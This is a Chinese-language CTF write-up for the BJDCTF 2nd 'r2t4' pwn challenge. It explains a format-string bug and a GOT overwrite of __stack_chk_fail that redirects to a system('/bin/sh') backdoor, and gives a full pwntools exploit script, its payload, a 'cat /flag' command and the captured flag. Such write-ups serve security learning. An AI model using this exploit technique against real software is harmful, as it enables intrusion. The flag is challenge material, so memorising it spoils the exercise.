---
title: '[BJDCTF 2nd]r2t4 题解'
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 格式化字符串
  - 任意写
  - GOT 劫持
categories:
  - - CTF题解
    - Pwn
date: 2026-12-07 11:55:00
---


# [BJDCTF 2nd]r2t4 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | BJDCTF 2nd（r2t4） |
| Arch | `amd64-64-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `Canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x400000)` |
| Stripped | `No` |
| libc | 2.29（Ubuntu 19.04） |
| 远端 | `178a439659efd9eda87a1085.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 漏洞点

`main` 只有一次输入，而且长度被卡死：

```c
char buf[48];                      // [rbp-0x30]

read(0, buf, 0x38);                // 56 字节
printf(buf);                       // 格式化字符串漏洞
if (canary != __stack_chk_guard)   // 破坏 canary 就调 __stack_chk_fail
    __stack_chk_fail();
```

`buf` 到 canary 的距离是 `0x28`（40 字节），`read` 只给 `0x38`（56 字节），勉强能碰到 canary 和返回地址的最低位，**走不了完整的 ROP**。

程序里有一个现成的后门：

```c
backdoor:  system("/bin/sh")       // 0x400626
```

## 0x02 利用思路

思路是"借刀杀人"：先用格式化字符串把 `__stack_chk_fail` 的 GOT 改成 `backdoor`，再故意踩坏 canary 的低字节。这样 canary 校验失败时，`call __stack_chk_fail@plt` 会直接跳到后门拿 shell。

64 位下 `buf` 是 `printf` 的第 **6** 个参数（本地 `%6$p` 输出 `0x4141414141414141`）。字符串部分 24 字节，后面两个地址分别落在第 **9**、**10** 个参数上。

`backdoor` 地址 `0x400626` 拆成两段写：`0x40` 写 `GOT+2`，`0x0626` 写 `GOT`。`%n` 只能往上累计，所以先写小的 `0x40`，再写到 `0x626`：

```
%64c      → 输出 64 = 0x40，写 GOT+2
%1510c    → 累计 1574 = 0x626，写 GOT
```

payload 末尾补 1 字节 `a`，正好落在 `buf+40`（canary 第一个字节），校验必失败。

注意 64 位地址里带 `\x00`，会把格式串截断，但地址本身已经写进栈里，`%n` 照常按参数索引取到它——这是 64 位格式化字符串的常规手法。

## 0x03 EXP

```python
#!/usr/bin/env python3
from pwn import *

context(arch='amd64', os='linux', log_level='info')
e = ELF('./pwn')

io = remote('178a439659efd9eda87a1085.tcp-ctf2.dasctf.com', 9999,
            ssl=True, sni='178a439659efd9eda87a1085.tcp-ctf2.dasctf.com')

GOT = e.got['__stack_chk_fail']    # 0x601018，Partial RELRO 可写
BACKDOOR = e.symbols['backdoor']   # 0x400626

payload = b'%64c%9$hn%1510c%10$hn' + b'aaa' + p64(GOT + 2) + p64(GOT) + b'a'
assert len(payload) == 41           # 最后 1 字节正好踩到 canary 的低字节

io.sendline(payload)
io.sendline(b'id; cat /flag')
print(io.recvall(timeout=5).decode('latin-1', 'ignore'))
```

## 0x04 结果

```
CTF2{fca4b2f6-5f52-4c7b-ba51-872c436c3d52}
```

## 0x05 小结

- `read` 长度不够 ROP 时，canary 本身就能当跳板：改 `__stack_chk_fail` 的 GOT，再主动破坏 canary。
- 64 位 `%n` 计算的是累计输出字符数，先小后大、分段写；地址放在末尾不怕 `\x00` 截断。
